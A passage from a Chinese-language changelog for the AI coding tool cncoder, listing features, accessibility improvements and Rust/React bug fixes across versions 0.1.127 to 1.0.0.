- **Editor.tsx**：新增 `focus-editor-tab` 事件监听，收到事件后 `setActiveTab` 切换到对应 diff 标签。
- **ChatPanel.tsx**：`multi_file_edit` 工具成功后展开区显示可点击文件列表，点击发送 `focus-editor-tab` 事件跳转 Editor diff 标签。
- **ChatPanel.tsx**：`FILE_EDITING_TOOLS` 同步新增 `multi_file_edit`/`hash_edit`。

##### DIFF-005: extractFilePaths 参数格式修复
- **Editor.tsx**：`extractFilePaths` 新增 Case 3 处理 `move_file`/`copy_file` 的 `source`/`destination` 参数格式。

#### 安全/健壮性修复

##### FIX-001: Mermaid XSS 防护
- **MermaidDiagram.tsx**：`mermaid.initialize` 显式设置 `securityLevel: "strict"`，配合 `dangerouslySetInnerHTML` 防止 XSS。

##### FIX-002: storage 原子写修复
- **storage.rs `write_json_atomic`**：临时文件命名从 `with_extension("json.tmp")` 改为 `with_file_name` 追加 `.tmp`，避免非 .json 路径命名错误；rename 失败时 `remove_file` 清理临时文件。

##### FIX-003: pricing 缓存刷新 Drop guard
- **pricing.rs `schedule_refresh`**：新增 `RefreshGuard` Drop guard，确保 panic/取消时 `REFRESH_IN_FLIGHT` 标志重置，避免永久阻塞缓存刷新。

#### 版本号

##### VER-001: 版本号 bump 0.1.132 → 1.0.0
- **所有 Rust crate Cargo.toml**（cncoder-core/codegraph/models/plugins/sandbox/server/tools/cli/gui）：版本号统一 bump 至 1.0.0。
- **gui/package.json**、**gui/src-tauri/tauri.conf.json**：版本号 bump 至 1.0.0。
- **Cargo.toml**（workspace 根）：版本注释 bump 至 1.0.0。
- **README.md**：项目状态从 🟡 Alpha 升级为 🟢 Stable，Phase 7/8 标记为完成。

## [0.1.132] - 2026-08-02

### 第20轮：新功能扩展（模型定价/进程标题/Mermaid/Skill 安装/配置向导）+ 前后端 Bug 修复（共 18 项）

#### 新功能

##### R20-NEW-001: 实时模型定价目录（models.dev 集成）
- **crates/cncoder-models/src/pricing.rs**（新增）：从 `https://models.dev/api.json` 拉取 140+ 提供商的每模型 input/output/cache_read/cache_write USD 价格。24 小时磁盘缓存（`~/.cncoder/cache/models_dev_pricing.json`），`lookup()`/`estimate_cost()` 永不阻塞网络——缓存缺失/过期时仅调度后台刷新并返回 `None`。内存缓存按磁盘路径键控避免 `CNCODER_HOME` 串扰；`REFRESH_IN_FLIGHT` AtomicBool 保证同一时刻仅一个刷新任务；测试构建和 `CNCODER_DISABLE_PRICING_REFRESH=1` 时不发起网络请求。OpenRouter 风格 ID（`anthropic/claude-...`）自动剥离前缀重试。
- **crates/cncoder-models/src/lib.rs**：导出 `pricing` 模块及 `ModelCost`/`estimate_cost`/`lookup`/`models_dev_provider_id`。
- **crates/cncoder-core/src/token_counter.rs**：新增 `estimate_call_cost`/`estimate_messages_cost`，基于定价目录估算单次调用或消息列表的 USD 成本。

##### R20-NEW-002: 统一存储抽象层
- **crates/cncoder-core/src/storage.rs**（新增）：提供 `cncoder_dir()`/`subdir()`/`ensure_dir()`/`read_json`/`read_json_or_default`/`write_json`/`write_json_atomic`/`cache_file`，作为 `~/.cncoder` 路径与 JSON 读写的单一来源（Single Source of Truth），消除 checkpoint/crash_recovery/session_store 等模块各自重复 `dirs::home_dir().join(".cncoder")` + `fs::read` + `serde_json` 的模式。原子写入通过临时文件 + rename 实现，写入前自动创建父目录。已声明为 pub 模块，待后续逐步迁移调用方。

##### R20-NEW-003: 跨平台进程标题管理
- **crates/cncoder-core/src/process_title.rs**（新增）：`set_title()` 跨平台设置进程标题（Linux/macOS 修改 argv[0]，Windows 设置控制台窗口标题）。Linux 上额外通过 `prctl(PR_SET_NAME)` 设置 `killall` 名为 `"cncoder"`（7 字符，满足 15 字符限制），让 `killall cncoder` 能精准匹配。`compact_process_title()` 将 prefix + name 合并并按字符（非字节）截断到 15 字符限制内。`OnceLock` 保证 `prctl` 仅首次调用执行。
- **crates/cncoder-cli/src/main.rs**：启动时调用 `set_client_generic_title()`（标题 `cncoder:client`），恢复会话时调用 `set_client_session_title(&session_id)`（标题 `cncoder:c:<id前缀>`）。

##### R20-NEW-004: 安全密钥输入（CLI 不回显）
- **crates/cncoder-core/src/secret_input.rs**（新增）：`read_secret(prompt)` 从 stdin 安全读取密码/API key。Unix 用 `libc::termios` 关闭 ECHO，Windows 用 `GetConsoleMode`/`SetConsoleMode` 关闭 `ENABLE_ECHO_INPUT`；非 TTY 环境降级为普通读取。`SecretString` 包装器在 `Drop` 时清零内存防止密钥残留，仅通过 `reveal()` 暴露只读引用（不实现 `Deref` 避免意外泄漏）。读取完毕后立即恢复终端原始终端设置。已声明为 pub 模块，待后续 CLI 密钥输入场景接入。

##### R20-NEW-005: Mermaid 图表渲染
- **gui/src/components/MermaidDiagram.tsx**（新增）：React 组件，将 Mermaid 源码渲染为 SVG。`useEffect` 内 `mermaid.initialize` 根据主题（`isDark`）切换 dark/default 主题；`securityLevel: strict` 剥离潜在危险内容。`isMountedRef` + `cancelled` 双重守卫防止卸载后 setState；cleanup 清理 mermaid.render 残留的临时 DOM 节点。加载态有 `role="status"`/`aria-live`，错误态显示原始源码便于调试。
- **gui/src/components/ChatPanel.tsx**：Markdown `code` 渲染器检测 `language-mermaid` 时交给 `MermaidDiagram` 组件渲染，其余语言仍走 `SyntaxHighlighter`。

##### R20-NEW-006: 聊天中 Git 仓库链接一键安装 Skill
- **gui/src/components/ChatPanel.tsx**：新增 `extractGitRepoUrl()` 检测消息中的 GitHub/GitLab/Bitbucket 仓库链接（排除 settings/explore/dashboard 等非仓库页面），`SkillInstallButton` 组件在链接旁渲染「安装 skill」按钮。安装流程：先通过 `list_plugins` 检查是否已安装（精确匹配仓库名避免误判）→ 首次点击进入确认态（3 秒超时自动恢复，防误操作）→ 再次点击调用 `install_skill_from_git` → 安装后拉取 `search_skills` 元数据显示触发词提示 → `dispatchEvent("plugins-changed")` 通知插件列表刷新。状态机覆盖 idle/confirming/installing/success/error 五态。

##### R20-NEW-007: 首次配置向导（3 步引导）
- **gui/src/components/Settings.tsx**：当 `configuredProviders.length === 0` 时显示 3 步配置向导（替代手动表单）：Step 1 选择提供商（网格按钮，标注免密钥/模型数/分类）→ Step 2 输入 API 密钥（显示/隐藏切换、可选端点）→ Step 3 测试并选择模型（datalist + 快捷选择按钮 + 内联测试结果）。步骤指示器带完成勾选标记；模型列表拉取完成后若当前模型不在列表中自动选中第一个。已有配置的提供商时仍显示原有手动配置表单。

##### R20-NEW-008: 插件管理器已安装标记 + 自动刷新
- **gui/src/components/PluginManager.tsx**：监听 `plugins-changed` 自定义事件，从聊天安装 skill 后自动刷新插件列表并提示「插件列表已更新」。市场浏览中通过 `installedNames`（useMemo 集合，小写匹配）标记已安装 skill——显示「已安装」徽章并将安装按钮替换为勾选图标，避免重复安装。

#### 前端逻辑修复

##### R20-FE-001: Settings 向导 Step 3 双重 test_connection 网络请求 + saveModelConfig 误报连接成功 [P1]
- **gui/src/components/Settings.tsx**：原向导 Step 3 按钮先调用 `test_connection` 再调用 `saveModelConfig`，而 `saveModelConfig` 内部也会测试连接，产生双重网络请求；且 `saveModelConfig` 内部 catch 不 re-throw，导致即使保存失败 `wizardTestResult` 仍误显示「连接成功」。修复：`saveModelConfig` 改为返回 `Promise<boolean>`（true=保存成功，false=测试或保存失败），向导按钮直接调用 `saveModelConfig` 并根据返回值设置 `wizardTestResult`，消除重复请求与误导性成功消息。

##### R20-FE-002: ChatPanel 双击 Reject 触发两次 rewind_last_checkpoint [P1]
- **gui/src/components/ChatPanel.tsx**：`handleRejectToolCall` 中 `await invoke("rewind_last_checkpoint")` 期间用户双击 Reject 会触发两次回滚——第一次回滚后检查点已变更，第二次会撤销更早的编辑，误伤已接受的修改。原有的 `hasRejected` 检查无效（`setToolCallDecisions` 在 await 之后才执行）。修复：新增 `isRejectingRef`（useRef），进入函数时置 true，`finally` 块重置 false，并发调用直接 return。

#### 后端逻辑修复

##### R20-BE-001: structured_edit 多字节字符切片 panic [High]
- **crates/cncoder-core/src/structured_edit.rs**：`find_matches_exact`/`find_matches_fuzzy` 中 `start = abs_pos + 1` 在 search 以多字节字符（中文/emoji）开头且存在 2+ 次匹配时，会落到字符中间导致下一次 `content[start..]` 切片 panic。改为 `start = abs_pos + search.len()`（非重叠匹配），既避免 panic 又与 `apply_replacements` 要求的非重叠区间一致。新增空 search 守卫（原实现 `find` 永远返回 `Some(0)` 且 start 不前进 → 死循环）。`map_normalized_to_raw` 原实现用 `raw.chars().enumerate()` 的字符索引 `i` 当作字节索引传入 `raw[skip..]`，多字节场景下 panic；重写为全程使用 `char_indices` 的字节偏移。新增 4 个多字节回归测试。

##### R20-BE-002: agent_runtime phase_start 不可变导致阶段耗时统计全部错误 [Medium]
- **crates/cncoder-core/src/agent_runtime.rs**：`phase_start: Instant` 为不可变字段，`transition_phase(&self)` 无法重置它，导致每次阶段转换都用运行启动时刻计算 elapsed——各阶段耗时全部错误且重入同一阶段时会累加。改为 `Mutex<Instant>`，`transition_phase` 中取出已耗时后立即重置为 `Instant::now()`。

##### R20-BE-003: agent 连续工具失败 break 仅退出内层循环 [Medium]
- **crates/cncoder-core/src/agent.rs**：工具按层执行时，某层触发 `MAX_CONSECUTIVE_TOOL_FAILURES` 上限后 `break` 仅退出内层 for 循环，外层 `for layer` 循环会继续执行后续层。后续层中的成功工具会把 `consecutive_tool_failures` 归零，绕过「自动停止」设计意图。在外层循环顶部加守护检查，一旦触发上限即 `break` 终止所有剩余层。

##### R20-BE-004: agent 强制压缩上下文失败 break 未设置错误消息 [Medium]
- **crates/cncoder-core/src/agent.rs**：强制压缩上下文失败时原 `break` 未设置 `success`/`final_message`，虽下方安全网会兜底设 `success=false`，但错误消息变为「已达到最大迭代次数」误导用户。显式设置 `final_message` 为真实失败原因 + `success = false`。

##### R20-BE-005: agent_checkpoint file_size 恒为 0 [Low]
- **crates/cncoder-core/src/agent_checkpoint.rs**：原实现 `file_size` 恒为 0（注释写「写入时计算」但从未真正计算），导致 `CheckpointSummary.file_size` 永远是 0。`save_checkpoint_to_disk` 改为返回写入字节数 `u64`，用于填充 in-memory 检查点与摘要（注：on-disk JSON 中 file_size 仍为 0，因序列化时无法预知自身大小，但用于展示/统计的 in-memory 摘要现在正确）。

##### R20-BE-006: post_edit lint 误报 passed + 子进程孤儿 + 反馈文案混淆 [Medium]
- **crates/cncoder-core/src/post_edit.rs**：
  - `run_lint` Unknown 项目类型原返回 `lint_passed()`，与 `run_tests`/`format_code` 的 Unknown 分支不一致，且误报 passed 会让 Agent 认为代码无问题。改为返回 `lint_skipped()`。
  - `run_command` 中 `tokio::process::Child` 默认 `kill_on_drop=false`，超时后 `wait_with_output` 的 future 被丢弃时子进程不会被终止，成为孤儿进程持续占用资源。开启 `kill_on_drop(true)`。
  - `format_feedback` 对所有 skipped 结果统一输出「测试被跳过」，对 lint 结果误称「测试」。用 `check_type` 区分「测试」/「检查」。

##### R20-BE-007: render_core 颜色支持检测测试断言过严 [Low]
- **crates/cncoder-core/src/render_core.rs**：`test_color_support_detection` 原仅允许 `Ansi256 | None`，但实际颜色支持取决于 `COLORTERM`/`TERM`/`NO_COLOR` 环境变量，现代终端（如 Windows Terminal）可能返回 `TrueColor`/`Ansi16`，导致测试在部分环境失败。放宽为允许所有合法 `ColorSupport` 变体。

#### 依赖更新

##### R20-DEP-001: 版本号 bump 0.1.131 → 0.1.132 + 新增 mermaid/proctitle 依赖
- **所有 Rust crate Cargo.toml**（cncoder-core/codegraph/models/plugins/sandbox/server/tools/cli）：版本号统一 bump 至 0.1.132。
- **gui/package.json**、**gui/src-tauri/Cargo.toml**、**gui/src-tauri/tauri.conf.json**：版本号 bump 至 0.1.132。
- **Cargo.toml**（workspace 根）：版本注释 bump 至 0.1.132。
- **crates/cncoder-core/Cargo.toml**：新增 `proctitle = "0.1"` 依赖（进程标题设置）。
- **gui/package.json**：新增 `mermaid ^11` 依赖。
- **README.md**：项目状态版本号更新至 0.1.132。
- **Cargo.lock**：同步更新依赖锁定版本。

---

**说明**：本版本含 8 项新功能、2 项前端 P1 修复、7 项后端修复、1 项依赖更新，共 18 项。其中 `storage.rs` 和 `secret_input.rs` 已作为 pub 模块声明，待后续逐步接入现有调用方。

## [0.1.131] - 2026-07-30

### 第19轮：UI 无障碍深度审查 + 前后端 Bug 修复（共 16 项修复）

#### UI 无障碍提升

##### R19-UI-001: 深色主题 --text-tertiary 颜色对比度不达标 [High]
- **index.css**: `--text-tertiary` 从 `#6a6a6a`（对比度 3.2:1）提升至 `#8c8c8c`（对比度 5.2:1），满足 WCAG AA 标准（4.5:1）。系统性修复，影响几乎所有组件的次要文字。

##### R19-UI-002: ConfirmDialog 缺少 focus trap / Esc / dialog ARIA 语义 [High]
- **ConfirmDialog.tsx**: 添加 `role="dialog"`、`aria-modal="true"`、`aria-labelledby`/`aria-describedby`；实现 focus trap（Tab/Shift+Tab 循环）；Esc 键关闭；打开时焦点移入对话框，关闭时恢复焦点到触发元素。

##### R19-UI-003: 可点击列表项缺少键盘支持 [High]
- **GitPanel.tsx**: 文件列表项添加 `tabIndex`、`role="button"`、`onKeyDown`（Enter/Space 触发）。
- **MemoryPanel.tsx**: 记忆条目列表项添加键盘支持。
- **SessionHistory.tsx**: 会话列表项添加键盘支持。
- **DiffViewer.tsx**: 检查点列表、diff 文件列表、git 文件列表三处添加键盘支持。

##### R19-UI-004: Settings 表单 label 未关联 input [High]
- **Settings.tsx**: `SettingField` 组件 label 添加 `htmlFor`；`ToggleSwitch` 新增 `aria-label` 属性（11 处调用均已传入对应标签）；关闭按钮和 API Key 显示/隐藏按钮添加 `aria-label`。

##### R19-UI-005: 图标按钮缺少 aria-label [High]
- **FileTree.tsx**: 4 个工具栏按钮（新建文件/新建文件夹/刷新/打开项目）添加 `aria-label`。
- **Terminal.tsx**: 清屏按钮和关闭按钮添加 `aria-label`。
- **Dashboard.tsx**: 刷新按钮添加 `aria-label`。

##### R19-UI-006: ProgressBar 缺少 role="progressbar" [Medium]
- **Dashboard.tsx**: `ProgressBar` 组件添加 `role="progressbar"`、`aria-valuenow`、`aria-valuemin`、`aria-valuemax`、`aria-label`。

##### R19-UI-007: Toast 颜色对比度不足 [High]
- **Toast.tsx**: success/error 改用 `text-black`（暗色文字在亮色背景上）；info 改用 `bg-accent-hover/90`（更深的青色背景，白色文字对比度 5.5:1）。

##### R19-UI-008: 切换按钮缺少 aria-pressed [Medium]
- **TitleBar.tsx**: 11 个工具栏切换按钮添加 `aria-pressed`。
- **StatusBar.tsx**: Plan/Act 模式切换和终端切换按钮添加 `aria-pressed`。

##### R19-UI-009: 加载状态缺少 aria-live [Medium]
- **Dashboard.tsx**: 加载状态添加 `role="status"`。
- **Settings.tsx**: 配置加载状态添加 `role="status"`、`aria-live="polite"`。
- **SymbolSearch.tsx**: 搜索中状态添加 `role="status"`、`aria-live="polite"`。
- **SearchPanel.tsx**: 搜索中状态添加 `role="status"`、`aria-live="polite"`。

##### R19-UI-010: 错误状态缺少重试按钮和 role=alert [Medium]
- **Dashboard.tsx**: 错误状态添加 `role="alert"` 和重试按钮。
- **Settings.tsx**: 配置加载失败添加 `role="alert"` 和重试按钮（通过 `reloadKey` 触发重新加载）。
- **SearchPanel.tsx**: 搜索失败添加 `role="alert"` 和重试按钮（通过 `searchNonce` 重新触发搜索）。

#### 前端逻辑修复

##### R19-FE-001: FileTree toggleDir 导致全树重渲染 [Medium]
- **FileTree.tsx**: `toggleDir` 的 `useCallback` 依赖从 `[expandedDirs, dirChildren]` 改为 `[]`，通过 `expandedDirsRef`/`dirChildrenRef` 读取当前值。避免每次目录操作导致所有可见 FileTreeNode 重渲染。

##### R19-FE-002: SearchPanel/SymbolSearch focus setTimeout 未清理 [Low]
- **SearchPanel.tsx**: useEffect cleanup 中添加 `clearTimeout(focusTimer)`。
- **SymbolSearch.tsx**: 同上修复。

##### R19-FE-003: GitPanel viewDiff 缺少 isMountedRef 检查 [Low]
- **GitPanel.tsx**: `viewDiff` 函数在 `await invoke(...)` 后添加 `if (!isMountedRef.current) return;` 检查，与同文件其他方法保持一致。

#### 后端 Bug 修复

##### R19-BE-001: batch.rs 回滚错误被静默丢弃 [Medium]
- **batch.rs**: `execute_transaction` 中 `let _ = self.rollback().await` 改为正确处理 `Result`，回滚失败时记录错误日志并在结果中标记，让调用方感知部分回滚失败。

##### R19-BE-002: persistent_memory.rs .ok() 掩盖 SQLite 查询错误 [Medium]
- **persistent_memory.rs**: `query_row(...).ok()` 改为 `match` 区分 `QueryReturnedNoRows`（合法 None）与其他 SQLite 错误（传播为 `CoreError::Internal`），避免锁超时/磁盘错误等被静默忽略导致 SQLite 与 Markdown 数据不一致。

##### R19-BE-003: HTTP 客户端回退缺少超时 [Low]
- **provider.rs**: `shared_http_client` 回退客户端添加 `connect_timeout` 和 `timeout(120s)`。
- **mcp.rs**: `McpHttpClient::new` 和 `with_headers` 回退客户端添加 `timeout(60s)` 和 `connect_timeout(10s)`。

## [0.1.130] - 2026-07-30

### 第18轮：UI 全面审查提升 + 前后端 Bug 修复（共 30+ 项修复）

#### UI 设计质量提升

##### R18-UI-001: Tailwind 缺失动画定义导致 Toast/Settings 动画失效 [High]
- **tailwind.config.js**: 添加 `slide-in` 和 `slide-in-right` 动画及关键帧定义。Toast 通知的 `animate-slide-in` 和设置面板的 `animate-slide-in-right` 之前引用了未定义的动画类，导致过渡效果完全失效。

##### R18-UI-002: 无效 Tailwind CSS 类名导致会话标签样式丢失 [High]
- **ChatPanel.tsx**: `bg-bg-primary`、`bg-bg-hover`、`text-text-primary` 等类名在配置中不存在。修正为 `bg-surface`、`bg-surface-hover`、`text-text`，激活态添加 `border-b-2 border-b-accent` 增强视觉区分。

##### R18-UI-003: ErrorBoundary 背景色类名无效 [High]
- **ErrorBoundary.tsx**: `bg-bg` 改为 `bg-surface`，修复错误页面背景色丢失。

##### R18-UI-004: 硬编码颜色未适配主题系统 [High]
- **MemoryPanel.tsx**: 分类标签颜色从 `bg-blue-500/15 text-blue-400` 等改为 `bg-info/15 text-info` 等主题语义色，适配深色/浅色/高对比度主题。
- **SymbolSearch.tsx**: 符号类型颜色从 `text-blue-400` 等改为 `text-info` 等语义色。
- **Settings.tsx**: 验证状态标签从 `bg-green-500/20 text-green-500` 改为 `bg-success/20 text-success`。
- **DiffViewer.tsx**: Diff 行颜色从 `bg-green-900/20 text-green-400` 等改为 `bg-success/15 text-success` 等语义色，同时修复 `text-gray-300`/`text-gray-500` 为 `text-text`/`text-text-tertiary`。

##### R18-UI-005: 代码高亮主题不跟随应用主题 [Medium]
- **ChatPanel.tsx**: `SyntaxHighlighter` 硬编码使用 `oneDark` 主题。改为根据 `useTheme()` 的 `isDark` 动态选择 `oneDark`/`oneLight`。

##### R18-UI-006: 按钮缺少 focus-visible 键盘焦点状态 [High]
- **index.css**: 为 `.btn-primary`、`.btn-secondary`、`.btn-danger` 添加 `focus-visible:ring-2` 样式。新增 `.btn-ghost`（图标按钮）、`.btn-success`、`.panel-header`、`.panel-title` 组件类。添加全局 `button:focus-visible` 样式确保所有按钮有键盘焦点反馈。

##### R18-UI-007: 图标按钮缺少 aria-label 无障碍标签 [High]
- **TitleBar.tsx**: 为全部 12 个工具栏按钮添加 `aria-label` 属性，屏幕阅读器可正确识别按钮用途。

##### R18-UI-008: Tooltip 主题不适配 [Low]
- **index.css**: Tooltip 从硬编码 `rgba(0,0,0,0.85)` 改为 `var(--surface-active)` 和 `var(--text)`，适配所有主题。

##### R18-UI-009: 弹窗响应式布局和遮罩一致性 [Medium]
- **SearchPanel.tsx/SymbolSearch.tsx**: 添加 `max-w-[90vw]` 防止小屏幕溢出。遮罩从透明改为 `bg-black/50`，z-index 统一为 `z-50`。

#### 前端逻辑 Bug 修复

##### R18-FE-001: useAgent setDroppedEventCount 在 setEvents updater 内调用 [High]
- **useAgent.ts**: 在 `setEvents` updater 函数内调用 `setDroppedEventCount` 违反 React 设计原则，StrictMode 下会导致计数翻倍。将 dropped 计数逻辑移到 updater 外部。

##### R18-FE-002: chatTransformers 未处理 session_stats 事件 [High]
- **chatTransformers.ts**: `appendEvents` 和 `rebuildDisplayItemsFromEvents` 的 switch 语句中缺少 `session_stats` case，导致该事件被静默丢弃。添加处理逻辑。

##### R18-FE-003: refAutocomplete lastIndexOf("@") 定位错误 [High]
- **refAutocomplete.ts**: 当输入中存在多个 `@` 符号时，`lastIndexOf("@")` 可能定位到错误的 `@`。改用正则匹配的 `index` 精确定位 `@` 位置。

##### R18-FE-004: SearchPanel 替换预览无竞态保护 [High]
- **SearchPanel.tsx**: `handlePreviewReplace` 缺少请求序列号保护，快速点击时旧结果可能覆盖新结果。添加 `replaceSeqRef` 竞态保护，同时为 `handleApplyReplace` 添加 `isMountedRef` 检查。

##### R18-FE-005: Settings 非原子性保存 [High]
- **Settings.tsx**: 8 个 `set_config` 调用逐个执行，中途失败导致配置部分保存。改用 `Promise.allSettled` 并行发送所有请求，确保所有请求都被发出。

##### R18-FE-006: ThemeContext 系统主题监听器未保护 localStorage [Medium]
- **ThemeContext.tsx**: `mediaQuery.addEventListener` 的 handler 中 `localStorage.getItem` 未包裹 try-catch，隐私模式下会抛出异常。添加 try-catch 保护。

##### R18-FE-007: SessionHistory 异步操作未检查 mounted 状态 [Medium]
- **SessionHistory.tsx**: `handleRestore`、`handleDeleteConfirm`、`handleBranch` 三个函数在 await 后未检查 `isMountedRef`，组件卸载后 setState 触发 React 警告。添加 `isMountedRef` 检查。

##### R18-FE-008: ChatPanel handleSend catch 块未检查 mounted [Medium]
- **ChatPanel.tsx**: `sendMessage` 抛出异常后，catch 块中 `setSessions` 和 `toast` 未检查 `isMountedRef`。添加检查。

##### R18-FE-009: useAgent stream_keepalive 事件类型不在联合类型中 [Low]
- **useAgent.ts**: `stream_keepalive` 在 switch 中处理但不在 `AgentStreamEvent["type"]` 联合类型中。添加类型定义。

##### R18-FE-010: AgentViewPanel 轮询频率未优化 [Medium]
- **AgentViewPanel.tsx**: 无论是否有活跃子智能体都每 2 秒轮询。改为有活跃子智能体时 2 秒轮询，无活跃时 10 秒轮询，减少资源消耗。

#### Rust 后端 Bug 修复

##### R18-BE-001: 生产代码遗留 debug 打印 [Medium]
- **code_metrics.rs:579**: `eprintln!("DEBUG fn match at line {}...")` 遗留在生产代码中，每次分析函数长度都向 stderr 输出调试信息。删除该行。

##### R18-BE-002: 异步函数中使用阻塞式 stdin 读取 [Medium]
- **mcp_server.rs:213-219**: `pub async fn run()` 内部使用 `stdin.lock().lines()` 同步阻塞读取，阻塞整个 tokio worker 线程。改用 `tokio::io::stdin()` + `AsyncBufReadExt::read_line()` 异步读取。

##### R18-BE-003: 括号深度计数器可能变为负数 [Low]
- **code_metrics.rs:594,670,730**: `depth -= 1` 在遇到未匹配的 `}` 时会使 depth 变为负数，可能导致函数体结束误判。添加 `if depth > 0` 守卫。

##### R18-BE-004: lines.len() - 1 在边界条件下有下溢风险 [Low]
- **code_metrics.rs:689**: `lines.len() - 1` 在 `lines` 为空时 panic（usize 下溢）。改为 `lines.len().saturating_sub(1)`。

##### R18-BE-005: PowerShell 命令中 drive 参数注入风险 [Low]
- **overnight.rs:916-920**: `drive` 来自路径首字符，UNC 路径以 `\\` 开头时会生成 `drive = "\:"` 注入到 PowerShell 命令。添加严格校验，仅允许 `[a-zA-Z]:` 格式。

## [0.1.129] - 2026-07-28

### 第17轮代码质量检查：API命名一致性、配置校验、资源限制、综合复查（共 9 项修复）

#### R17-BUG-001: code_metrics.rs UTF-8 字节边界 panic [High]

- **code_metrics.rs:1561**: `&item.content[..57]` 使用固定字节索引对 UTF-8 字符串切片，若内容包含多字节字符（如中文）且字节 57 落在字符中间会触发 panic。使用 `is_char_boundary()` 回退到最近的字符边界修复，参照 failover.rs:333-338 和 attempt_tracker.rs:284-291 的修复模式。

#### R17-BUG-002: updater.rs unreachable! 改为返回错误 [Medium]

- **updater.rs:977**: `install_update_unix` 在非 Unix 平台的占位实现使用 `unreachable!()`，改为 `anyhow::bail!()` 返回错误，避免未来调用顺序变更时 panic。

#### R17-BUG-003: background_indexer 文件读取无大小限制（OOM 风险）[High]

- **background_indexer.rs**: `index_file()` 和 `get_file_hash()` 使用 `std::fs::read_to_string` 全量读取文件，无大小上限。增加 5MB 文件大小检查，超过则跳过并记录 warn 日志，避免大文件（如 minified JS、巨型 JSON）导致 OOM。

#### R17-BUG-004: sync_engine 文件读取无大小限制 [Medium]

- **sync_engine.rs**: `read_to_string_no_bom()` 在多个同步路径中被调用，均无文件大小检查。增加 5MB 上限检查，与 background_indexer 保持一致。

#### R17-BUG-005: server update_config 不校验 context_window 范围 [High]

- **handlers/config.rs:82**: `PUT /api/config` 的 `context_window` 直接赋值，无范围检查。增加 `< 1000` 时返回 `ApiError::bad_request`，防止 0 值触发 TokenBudget 计算除零 panic。

#### R17-BUG-006: core config.rs context_window 文件来源值无下限校验 [High]

- **config.rs:load()**: 此前仅 env override 路径有 1000 下限检查（R5-BUG-007），用户在 TOML 中写 `context_window = 0` 不会被发现。在 `load()` 末尾增加统一校验，低于 1000 时重置为默认值 200000。

#### R17-BUG-007: execute_batch_tasks 无并发上限 [High]

- **main.rs:2573**: `execute_batch_tasks` 对所有任务通过 `tokio::spawn` 直接并行启动，无 Semaphore 限制。引入 `tokio::sync::Semaphore`（默认上限 4），防止大量任务同时启动导致 CPU 过载、文件句柄耗尽、provider 限流。

#### R17-BUG-008: IndexProgress/IndexResult/IndexStatus 同名类型冲突 [P0]

- **background_indexer.rs**: `IndexProgress`、`IndexResult`、`IndexStatus` 与 `sync_engine.rs` 中的同名类型冲突，字段集截然不同，通过 `pub mod background_indexer` 对外可访问，使用者极易混淆。重命名为 `BackgroundIndexProgress`、`BackgroundIndexResult`、`BackgroundIndexStatus`，消除歧义。

#### R17-BUG-009: MCP 客户端 fetch_tools 与 list_tools 命名不一致 [P1]

- **mcp.rs**: `McpHttpClient::fetch_tools` 与 `McpClient::list_tools` 命名不一致，而 `list_resources`/`list_prompts` 都用 `list_*` 前缀。将 `McpHttpClient::fetch_tools` 重命名为 `list_tools`，`McpStdioClient::fetch_tools`（私有方法）重命名为 `fetch_tool_list` 以避免与公共 `list_tools` 冲突。

#### R17-REVIEW-001: API 命名一致性审查 [检查通过，保留现状]

- snake_case 函数命名：所有 `pub fn` 均遵循 snake_case，未发现 camelCase 混用
- 结果类型别名：`SandboxResult`/`ModelResult`/`ToolResult`/`PluginResult`/`CodeGraphResult`/`CoreResult` 全部遵循统一模式
- Provider 结构体命名：`OpenAiProvider`/`AnthropicProvider`/`GeminiProvider` 等均遵循 `<Vendor>Provider` 模式
- `save_*` 一致性：所有持久化方法均使用 `save_*` 前缀
- 模块路径与文件名匹配：所有 `pub mod X;` 声明都对应 `X.rs` 或 `X/mod.rs` 文件

#### R17-REVIEW-002: 资源限制审查 [部分修复，保留现状]

- 良好实践已实现：LRU 缓存淘汰（result_cache_capacity=64）、FileWatcher pending 上限（MAX_PENDING_FILES=10000）、共享 HTTP 客户端 + 连接池、完整超时体系（推理 120s/Agent 1800s/流式 idle 60s）、指数退避重试 + jitter、JoinSet 自动 abort、取消令牌机制
- 保留现状项：`cost_cap`/`token_cap` 默认 None（设计决策，有 max_iterations=50 和 agent_timeout_secs=1800s 兜底）、`MAX_GOAL_REACT` 硬编码常量（功能正常，未来可配置化）

## [0.1.128] - 2026-07-28

### 第16轮代码质量检查：异步阻塞、错误类型一致性、测试覆盖（共 1 项修复）

#### R16-BUG-001: run_tool_command 超时错误信息缺少超时秒数 [Low]

- **executor.rs**: `run_tool_command()` 中超时错误 `"命令执行超时".to_string()` 改为 `format!("命令执行超时（{}秒）", timeout_secs)`，便于调试时快速定位超时配置

#### R16-REVIEW-001: 异步阻塞调用审查（13 处）[检查通过]

- **std::thread::sleep**（18 处）：全部位于测试代码或同步函数中，无 async 运行时阻塞
  - `mcp.rs:949`：Drop 中的等待已用 `std::thread::spawn` 隔离（设计良好）
  - `codegraph_tools.rs:1730`：已用 `tokio::task::spawn_blocking` 包装（设计良好）
- **std::fs**（30 处）：全部位于同步函数或 `spawn_blocking` 闭包中，无异步阻塞

#### R16-REVIEW-002: 错误类型一致性审查 [检查通过，保留现状]

- `setup_hints.rs`、`notify_email.rs`、`productivity.rs` 使用 `Result<T, String>` 而非专用错误类型
  - 这三个模块目前为死代码（R15 已确认），暂不重构
- `executor.rs` 归档操作中 `.map_err(|e| e.to_string())` 模式
  - 属于设计决策（统一不同归档库的错误类型），非 bug
- `agent.rs` checkpoint 操作中 `format!` 错误转换
  - R14 已添加上下文信息，当前为函数签名约束

## [0.1.127] - 2026-07-28

### 第15轮代码质量改进：依赖清理、冗余clone消除、死代码审查（共 13 项修复）

#### R15-BUG-001: tool_suggestion.rs 测试中 .to_string().to_string() 冗余调用 [Low]

- **tool_suggestion.rs**: `test_suggest_with_recent_tools` 中 `"rs".to_string().to_string()` 和 `"read".to_string().to_string()` 为冗余双重转换，改为单次 `.to_string()`

#### R15-DEP-001~007: 移除 7 个未使用的依赖项 [Medium]

- **cncoder-tools/Cargo.toml**: 移除 `jsonrpsee`（MCP 实际使用 reqwest HTTP+SSE）、`anyhow`（错误处理统一使用 thiserror）
- **cncoder-sandbox/Cargo.toml**: 移除 `async-trait`（无 `#[async_trait]` 使用）、`anyhow`
- **cncoder-codegraph/Cargo.toml**: 移除 `async-trait`、`anyhow`、`glob`（使用自定义 `glob_to_regex`）
- **cncoder-plugins/Cargo.toml**: 移除 `anyhow`、`cncoder-sandbox`（未直接引用）

#### R15-PERF-001~005: 消除 5 处冗余 clone [Low]

- **provider.rs:2867**: Gemini `chat_stream` 中 `request.model.clone()` 改为 move `request.model`（owned 值后续不再使用）
- **provider.rs:3662**: Wenxin `chat_stream` 中同上
